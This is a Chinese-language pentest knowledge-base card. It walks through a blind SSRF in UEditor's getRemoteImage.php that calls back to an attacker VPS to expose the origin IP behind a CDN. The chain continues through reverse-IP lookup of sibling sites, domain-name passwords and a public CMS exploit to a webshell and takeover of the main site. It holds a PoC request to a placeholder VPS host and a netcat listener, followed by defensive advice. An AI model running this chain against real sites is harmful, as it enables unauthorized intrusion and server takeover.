---
id: web-generic-ssrf-callback-origin-ip-reverse-sibling-webshell
title: 盲 SSRF 回连 VPS 泄露源站真实 IP 绕过 CDN，反查同 IP 旁站并用域名弱口令进后台 getshell
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-callback-origin-ip-reverse-ip-sibling-weakpass-webshell
tags:
- ssrf
- origin-ip
- cdn-bypass
- reverse-ip
- sibling-vhost
- weak-password
- webshell
- thinkphp
- onethink
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V928
  verified_at: '2026-11-17T21:16:55+08:00'
  notes: 已对照原文与9张图核对：ThinkPHP3.2.3beta 错误页、V内容管理框架1.1.141019 后台指纹、UEditor getRemoteImage upfile 盲 SSRF（nc -lvp 10092 收到回连、Cloudflare 504）、微步 IP 反查 39 域名、旁站口令=域名弱口令、蚁剑 /srv 站点根均与卡一致；dedup 仅自身命中，其余 top 候选均为 related/new，非同链；原文未标注组件受影响版本，无 CVE；PoC 来自原文未复跑
url: /docs/web/generic/ssrf/web-generic-ssrf-callback-origin-ip-reverse-sibling-webshell/
draft: false
kb_aliases:
- SSRF 获取真实 IP
- SSRF 回连泄露源站 IP
- 绕 CDN 找源站
- IP 反查旁站
- 密码为域名
- 旁站弱口令 getshell
---

## 一句话结论

当主站套 CDN 且存在盲 SSRF 时，让服务器主动请求攻击者 VPS，可从回连连接的源地址得到源站真实/出口 IP，绕开 CDN；再用 IP 反查平台枚举同 IP 上的旁站域名，对旁站后台测试与域名相关的弱口令，登录后用该 CMS 的公开 exp 拿 webshell，并借同服务器的目录访问权限跨入主站完成接管。

## 原理

- **CDN 只隐藏域名入口，不改变源站出站**：访问者解析到的是 CDN 边缘 IP，常规扫描打不到源站；但源站服务器自己发起出站请求时，TCP 连接的源地址就是源站公网出口（或 NAT 出口）IP，这是与域名解析无关的侧信道。
- **盲 SSRF 即可当探针**：OneThink 系 CMS 沿用的 UEditor `getRemoteImage.php` 把 `upfile` 参数当 URL 由服务端抓取，不做地址白名单；即使响应超时/不回显，连接已经发出，攻击者 VPS 的监听器能记录来源地址。
- **反查同 IP 旁站**：IP 反查平台返回该 IP 上解析/曾解析过的域名列表；同一台服务器常承载主站与多个旁站（旧站、测试站、客户站），旁站的运维强度往往低于主站。
- **域名弱口令规律**：管理员把口令设为站点域名（看似复杂实则可预测），人工按域名逐一尝试即可命中；进入后台后再借该 CMS 的公开 exp（上传/模板/反序列化等）执行代码。
- **同服务器跨站**：旁站 webshell 的运行用户可读取同机其它 vhost 的目录（如 /srv 下的主站源码目录），从而读取主站配置、替换文件或直接接管主站，这也解释了为何打旁站能“跨到主站”。

## 触发条件

- 主站前台经 CDN 加速（响应头 Server: cloudflare 等），域名解析不到源站。
- 站点存在可出网的 SSRF（本例为 UEditor `getRemoteImage.php` 的 `upfile` 任意 URL 抓取），且不需要回显。
- 源站出口 IP 能被反查平台收录，同 IP 存在其它可访问域名/旁站。
- 旁站后台可访问且存在弱口令（如口令与域名相同），并存在公开 exp 或可利用功能。
- 旁站与主站同服务器或同内网，目录权限未隔离。

## 利用步骤

1. 指纹识别：页面框架识别为 ThinkPHP，错误页泄露版本 3.2.3beta；后台风格与 TP 不符，报错页进一步泄露 V内容管理框架 1.1.141019（OneThink），确定走 OneThink 的公开 SSRF exp。
2. 先试 XSS/注入/后台日志 fuzzing：日志路径 `/Runtime/Logs/Admin/*.log` 可 fuzz 出但内容只有扫描器 payload，无凭据，放弃。
3. 在 VPS 上启动监听：`nc -lvp 10092`。
4. 向目标发送盲 SSRF 请求：`POST /Public/static/ueditor/php/getRemoteImage.php`，body 为 `upfile=http://<vps>:10092/`。
5. VPS 收到来自目标服务器的回连，记录连接源 IP，即源站真实/出口 IP（已绕过 CDN）。
6. 用 IP 反查平台（如微步）查该 IP 的域名列表（本例 39 个），剔除反查错误/无关域名。
7. 对旁站后台批量测试弱口令，命中一个口令等于站点域名的管理员账号，登录后台。
8. 在后台/网上搜索该 CMS 的公开 exp 并利用，取得 webshell（本例蚁剑连接，目录含 /srv/ 下的站点根）。
9. 借 webshell 浏览同机其它 vhost 目录，读取/接管主站文件与配置，完成对主站的突破。

## PoC

```http
POST /Public/static/ueditor/php/getRemoteImage.php HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: <len>

upfile=http://<vps-ip>:10092/
```

```bash
# VPS 侧：记录目标回连的源地址（源站真实/出口 IP）
nc -lvp 10092

# 拿到 IP 后在反查平台查询同 IP 域名列表，再对旁站后台试探
# 弱口令规律：用户名/密码与站点域名相关
```

```text
# 后续：旁站后台登录 -> 该 CMS 公开 exp -> webshell -> 同机主站目录
```

## 变体与关联

- 回连通道可用 DNSLog/Ceye/Interactsh 代替 VPS+nc；有回显的 SSRF 还可直接读内网服务与云元数据。
- 反查来源可用微步、C 段扫描、证书透明日志、历史 DNS 等替代或交叉验证。
- 关联 [[web-generic-ssrf-j2eefast-ueditor-catchimage]]：同为 UEditor 远程抓取 SSRF，但走 catchimage/source[] 且有文件落盘。
- 关联 [[web-java-component-jeecms-ueditor-getremoteimage-ssrf-jsp-file-write]]：同为 getRemoteImage upfile sink，目的是把远程 JSP 写成 webshell；本卡目的是拿源站真实 IP 后转向旁站。
- 关联 [[pentest-recon-cdn-detection-multiregion-ping-origin-ip]]、[[pentest-recon-censys-cert-origin-ip-hosts]]：其他绕 CDN 找源站方法，可与 SSRF 回连互相印证。
- 关联 [[web-generic-sqli-outfile-unwritable-reverse-ip-sibling-vhost-webshell]]：同样用反查同 IP 旁站完成突破，但入口是 SQLi 写文件不可写，本卡入口是盲 SSRF。
- 边界：目标无 SSRF 或出站被完全阻断、反查不到旁站、旁站强口令且无公开 exp、旁站与主站做了容器/用户隔离时，链路不成立。

## 检测与防御

- 防御：SSRF 入口对目标做协议/域名白名单并在解析后校验 IP，禁止访问公网任意地址；关闭 UEditor 不必要的远程抓取接口。
- 防御：源站出站统一走 NAT/代理固定地址并做审计；CDN 回源与出站分离，避免出站 IP 暴露源站；源站仅允许 CDN 回源段访问。
- 防御：旁站与主站分服务器/分用户隔离，目录不可互相读取；后台口令使用与域名无关的强口令并启用 MFA、限制来源 IP。
- 检测：UEditor getRemoteImage/catchimage 等接口出现外部 URL 参数；源站主机异常出站连接；同一 IP 多个站点在短时间内被批量尝试后台登录；旁站 webroot 出现新 webshell 文件并被连接。
